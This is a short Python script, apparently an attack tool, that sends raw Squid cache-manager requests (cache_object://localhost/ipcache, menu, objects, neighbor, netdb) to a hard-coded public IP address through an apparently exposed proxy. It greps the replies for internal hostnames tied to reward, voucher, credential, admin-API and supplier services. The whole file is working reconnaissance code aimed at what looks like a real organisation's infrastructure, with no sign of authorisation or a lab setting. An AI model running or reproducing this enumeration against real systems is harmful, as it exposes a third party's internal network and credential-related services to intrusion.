import socket, re

BUD = [3500]
def out(s):
    if BUD[0] <= 0:
        return
    s2 = s[:BUD[0]]
    print(s2, flush=True)
    BUD[0] -= len(s2) + 1

def raw(ip, port, payload, timeout=6, cap=80000):
    try:
        s = socket.create_connection((ip, port), 4)
        s.settimeout(timeout)
        s.sendall(payload)
        d = b''
        while len(d) < cap:
            try:
                c = s.recv(8192)
            except socket.timeout:
                break
            if not c:
                break
            d += c
        s.close()
        h, _, b = d.partition(b'\r\n\r\n')
        ls = h.split(b'\r\n')
        return (ls[0].decode('latin1', 'replace') if ls else ''), b
    except Exception as e:
        return 'ERR ' + repr(e)[:40], b''

def co(action):
    return raw('3.33.252.102', 80,
               ('GET cache_object://localhost/%s HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/7.88\r\nAccept: */*\r\nConnection: close\r\n\r\n' % action).encode())

def dechunk(b):
    t = b.decode('latin1', 'replace')
    outl = []; i = 0
    while i < len(t):
        j = t.find('\r\n', i)
        if j < 0:
            outl.append(t[i:]); break
        hx = t[i:j].strip()
        try:
            n = int(hx, 16)
        except Exception:
            outl.append(t[i:]); break
        if n == 0:
            break
        outl.append(t[j + 2: j + 2 + n]); i = j + 2 + n + 2
    return ''.join(outl)

STRONG = re.compile(r'(rewardgateway|rewardgate|retailmeta|admin-api|wellbeing|storedvalue|supplier|credential|voucher|ecode|rg-?core|api-gateway|bminus|movespring|elb|internal)', re.I)

st, b = co('ipcache')
t = dechunk(b)
lines = [l.strip('\r') for l in t.split('\n')]
print('IPC head', st[:14], len(t), len(lines), flush=True)
cnt = 0
for l in lines:
    if STRONG.search(l):
        cnt += 1
        out('IPS ' + ' '.join(l.split())[:120])
out('IPS total=%d' % cnt)

st, b = co('menu')
t = dechunk(b)
names = []
for l in t.split('\n'):
    l2 = l.strip()
    if not l2:
        continue
    parts = l2.split()
    names.append(parts[0])
out('MENU n=%d names=%s' % (len(names), ','.join(names)[:500]))
out('MENU has config: %s' % ('config' in t))

st, b = co('objects')
t = dechunk(b)
out('OBJ %s len=%d %s' % (st[:14], len(t), ' '.join(t.split())[:260]))

st, b = co('neighbor')
t = dechunk(b)
out('NBR %s len=%d %s' % (st[:14], len(t), ' '.join(t.split())[:200]))

st, b = co('netdb')
t = dechunk(b)
out('NETDB %s len=%d %s' % (st[:14], len(t), ' '.join(t.split())[:200]))
out('END')
